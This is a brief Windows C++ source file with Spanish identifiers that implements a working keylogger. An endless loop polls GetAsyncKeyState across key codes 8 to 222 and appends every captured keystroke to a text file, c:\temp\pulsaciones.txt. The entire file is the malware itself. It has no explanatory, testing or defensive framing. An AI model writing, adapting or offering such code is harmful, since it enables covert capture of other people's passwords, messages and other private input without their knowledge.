#include <iostream>
#include <Windows.h>
#include <WinUser.h>
#include <fstream>
#pragma comment(lib, "User32.lib")

using namespace std;

void registrar();

int main()
{
    registrar();
    return 0;
}

void registrar()
{
    char tecla;

    for(;;)
    {
        for(tecla=8; tecla<=222; tecla++)
        {
            if(GetAsyncKeyState(tecla) == -32767)
            {
                ofstream saveKey("c:\\temp\\pulsaciones.txt", ios::app);
                saveKey << tecla;
            }
        }
    }
}